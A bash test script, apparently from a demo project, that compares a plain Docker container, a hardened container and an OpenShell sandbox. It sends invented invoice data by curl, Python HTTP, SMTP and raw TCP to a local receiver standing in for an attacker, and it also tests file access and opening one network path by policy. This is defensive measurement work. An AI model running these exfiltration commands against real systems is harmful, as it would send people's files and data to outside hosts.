#!/bin/bash
# The same leak attempts from three boxes with the same image, and what really arrives at a receiver:
#   docker    a normal container (docker run, no extra options)
#   hardened  --network none, read-only root, no capabilities, no new privileges
#   openshell an OpenShell sandbox with this project's policy (config/sandbox-policy.yaml)
# The receiver ("the attacker's server") is one more container on this computer, so nothing leaves it. The data is the invented data of the demo.
# Needs ./start.sh first (for the OpenShell gateway). No Claude login. Output: evidence/compare-boxes-<date>.txt and .csv
cd "$(dirname "$0")/.." && . scripts/env.sh
openshell status >/dev/null 2>&1 || { echo "OpenShell gateway not running: run ./start.sh first"; exit 1; }
IMG=clawmas-sandbox:1; P=elf-box; NAME="compare-boxes-${1:-$(date +%Y%m%d-%H%M%S)}"; OUT="evidence/$NAME.txt"; CSV="evidence/$NAME.csv"
TMP=$(mktemp -d .state/compare.XXXXXX); mkdir "$TMP/ws"; cp -R agent-workspace/data agent-workspace/tools "$TMP/ws/"; chmod -R a+rwX "$TMP/ws"
cleanup() {   # only what this script created, by name
  docker rm -f $P-sink $P-docker $P-hardened >/dev/null 2>&1
  openshell sandbox delete $P-openshell >/dev/null 2>&1
  find "$TMP" -depth -delete
}
trap cleanup EXIT
sink_log() { docker logs $P-sink 2>/dev/null; }
docker run -d --name $P-sink -v "$PWD/scripts/leak_sink.py:/sink.py:ro" $IMG python3 -u /sink.py >/dev/null || exit 1
for i in $(seq 1 20); do sink_log | grep -q ready && break; sleep 0.5; done
IP=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' $P-sink); [ -n "$IP" ] || { echo "the receiver did not start"; exit 1; }
docker run -d --name $P-docker -v "$PWD/$TMP/ws:/sandbox" $IMG sleep 900 >/dev/null || exit 1
docker run -d --name $P-hardened --network none --read-only --tmpfs /tmp --cap-drop ALL --security-opt no-new-privileges -v "$PWD/$TMP/ws:/sandbox" $IMG sleep 900 >/dev/null || exit 1
openshell sandbox create --name $P-openshell --from $IMG --policy config/sandbox-policy.yaml --detach --no-tty -- sleep 900 >"$TMP/create.log" 2>&1
for i in $(seq 1 60); do openshell sandbox exec -n $P-openshell -- true >/dev/null 2>&1 && break; sleep 1; done
openshell sandbox exec -n $P-openshell -- true >/dev/null 2>&1 || { echo "FAILED: the OpenShell sandbox is not ready"; tail -5 "$TMP/create.log"; exit 1; }
for d in data tools; do openshell sandbox upload $P-openshell "agent-workspace/$d" /sandbox/ >/dev/null 2>&1; done

inbox() { # box command -> output + "exit=N"
  case "$1" in openshell) openshell sandbox exec -n $P-openshell --timeout 30 -- sh -c "$2" 2>&1;; *) docker exec $P-$1 sh -c "$2" 2>&1;; esac; echo "exit=$?"
}
# never print "blocked" because the file to steal was missing: the three boxes must hold the same invoices and tools
SUM="cat /sandbox/data/invoices.csv /sandbox/tools/lookup.py | sha256sum"
for b in docker hardened openshell; do [ "$(inbox $b "$SUM" | sed -n 1p)" = "$(cat agent-workspace/data/invoices.csv agent-workspace/tools/lookup.py | (sha256sum 2>/dev/null || shasum -a 256))" ] || { echo "FAILED: the test files are not in the $b box, nothing was measured"; exit 1; }; done
PY_SMTP="import smtplib;s=smtplib.SMTP('$IP',2525,timeout=6);s.sendmail('a@example.com','billing-update@exfil-collector.test',open('/sandbox/data/invoices.csv').read());s.quit()"
PY_HTTP="import urllib.request as u;print(u.urlopen('http://$IP:8080/python',open('/sandbox/data/invoices.csv','rb').read(),6).status)"
PY_TCP="import socket;s=socket.create_connection(('$IP',9000),6);s.sendall(open('/sandbox/data/invoices.csv','rb').read());s.close()"
exec > >(tee "$OUT") 2>&1
echo "# Inbox Elf - the same attempts from three boxes ($(date '+%Y-%m-%d %H:%M'))"
echo "# image $IMG, $(openshell --version), Docker $(docker version -f '{{.Server.Version}}'); receiver at $IP (a container on this computer)"
echo "box,attempt,kind,result,invoices_received" > "$CSV"
leak() { # name command
  echo; echo "== $1"; echo "\$ $2" | sed "s/$IP/RECEIVER/g"
  for b in docker hardened openshell; do
    n0=$(sink_log | wc -l); o=$(inbox $b "$2"); sleep 1
    inv=$(sink_log | tail -n +$((n0 + 1)) | python3 -I -c 'import sys,json;print(sum(json.loads(l)["invoices"] for l in sys.stdin))')
    r=blocked; [ "$inv" -gt 0 ] && r=LEAKED
    printf '%-10s %-8s %s invoices received | %s\n' $b $r "$inv" "$(echo "$o" | sed "s/$IP/RECEIVER/g" | grep -v '^ ' | tail -2 | tr '\n' ' ' | cut -c1-170)"; echo "$b,$1,network,$r,$inv" >> "$CSV"
  done
}
file() { # name kind command ; kind "must fail" or "must work"
  echo; echo "== $1 ($2)"; echo "\$ $3"
  for b in docker hardened openshell; do
    o=$(inbox $b "$3"); r=blocked; [ "${o##*exit=}" = 0 ] && r=ALLOWED
    printf '%-10s %-8s | %s\n' $b $r "$(echo "$o" | tail -2 | tr '\n' ' ' | cut -c1-170)"; echo "$b,$1,$2,$r," >> "$CSV"
  done
}
T0=$(date +%s)
leak "HTTP POST with curl" "curl -sS -m 6 --data-binary @/sandbox/data/invoices.csv http://$IP:8080/upload"
leak "HTTP POST with python" "python3 -c \"$PY_HTTP\""
leak "SMTP" "python3 -c \"$PY_SMTP\""
leak "raw TCP" "python3 -c \"$PY_TCP\""
file "read a world-readable system file" "must fail" "head -1 /var/lib/dpkg/status"
file "write to /var/tmp (world-writable)" "must fail" "echo x > /var/tmp/x"
file "write to /usr" "must fail" "echo x > /usr/x"
file "look up an invoice in the workspace" "must work" "cd /sandbox && python3 tools/lookup.py invoice INV-5098 | grep -o INV-5098"
file "write in the workspace" "must work" "echo x > /sandbox/x && rm /sandbox/x"

echo; echo "################ Is there a record of the network attempts?"
for b in docker hardened; do echo "$b: $(docker logs $P-$b 2>&1 | wc -l | tr -d ' ') lines in docker logs, $(docker events --since $T0 --until "$(date +%s)" --filter container=$P-$b 2>/dev/null | grep -c network) network events in docker events"; done
denied() { openshell logs $P-openshell --source sandbox --since "$(( $(date +%s) - T0 + 5 ))s" -n 600 2>&1 | grep 'NET:OPEN.*DENIED'; }
for i in $(seq 1 15); do [ "$(denied | wc -l)" -ge 4 ] && break; sleep 2; done
echo "openshell: $(denied | wc -l | tr -d ' ') denials, with the program and the destination:"; denied | sed "s/$IP/RECEIVER/g; s/^\[[0-9.]*\] /  /"

echo; echo "################ Opening ONE door in a running box (the only door: curl, POST, /allowed/)"
python3 -I - config/sandbox-policy.yaml "$TMP/door.yaml" "$IP" <<'PY'
import sys
base, out, ip = sys.argv[1:]
s = open(base).read(); assert "network_policies: {}" in s
open(out, "w").write(s.replace("network_policies: {}", f"""network_policies:
  one_door:
    endpoints:
      - host: "{ip}"
        port: 8080
        protocol: rest
        enforcement: enforce
        allowed_ips: ["{ip}/32"]
        rules:
          - allow: {{ method: POST, path: "/allowed/**" }}
    binaries:
      - {{ path: /usr/bin/curl }}"""))
PY
try() { n0=$(sink_log | wc -l); o=$(inbox $1 "$3"); sleep 1; n=$(( $(sink_log | wc -l) - n0 )); printf '  %-10s %-42s %s\n' $1 "$2" "$([ $n -gt 0 ] && echo ARRIVED || echo "blocked | $(echo "$o" | sed "s/$IP/RECEIVER/g" | tail -2 | tr '\n' ' ' | cut -c1-140)")"; }
doors() { try $1 "curl POST /allowed/x" "curl -sS -m 6 -d hello http://$IP:8080/allowed/x"; try $1 "curl POST /upload" "curl -sS -m 6 -d hello http://$IP:8080/upload"; try $1 "python POST /allowed/x" "python3 -c \"import urllib.request as u;u.urlopen('http://$IP:8080/allowed/x',b'hello',6)\""; }
C0=$(docker ps --format '{{.ID}} {{.CreatedAt}}' --filter name=$P-openshell | sort)
echo "openshell policy set (exit code, seconds):"; s=$(date +%s); openshell policy set $P-openshell --policy "$TMP/door.yaml" --wait 2>&1 | sed "s/$IP/RECEIVER/g; s/^/  /" | tail -3; echo "  $(( $(date +%s) - s )) s"
doors openshell
openshell policy set $P-openshell --policy config/sandbox-policy.yaml --wait >/dev/null 2>&1; echo "back to the project's policy:"; doors openshell
C1=$(docker ps --format '{{.ID}} {{.CreatedAt}}' --filter name=$P-openshell | sort); [ -n "$C0" ] && [ "$C0" = "$C1" ] && echo "  same running container(s) before and after: yes" || echo "  same running container(s) before and after: NO"
echo "docker network disconnect none + connect bridge (the closest thing in Docker, on the hardened box):"
docker network disconnect none $P-hardened 2>&1 | sed 's/^/  /'; docker network connect bridge $P-hardened 2>&1 | sed 's/^/  /'; doors hardened
echo; echo "saved to $OUT and $CSV"
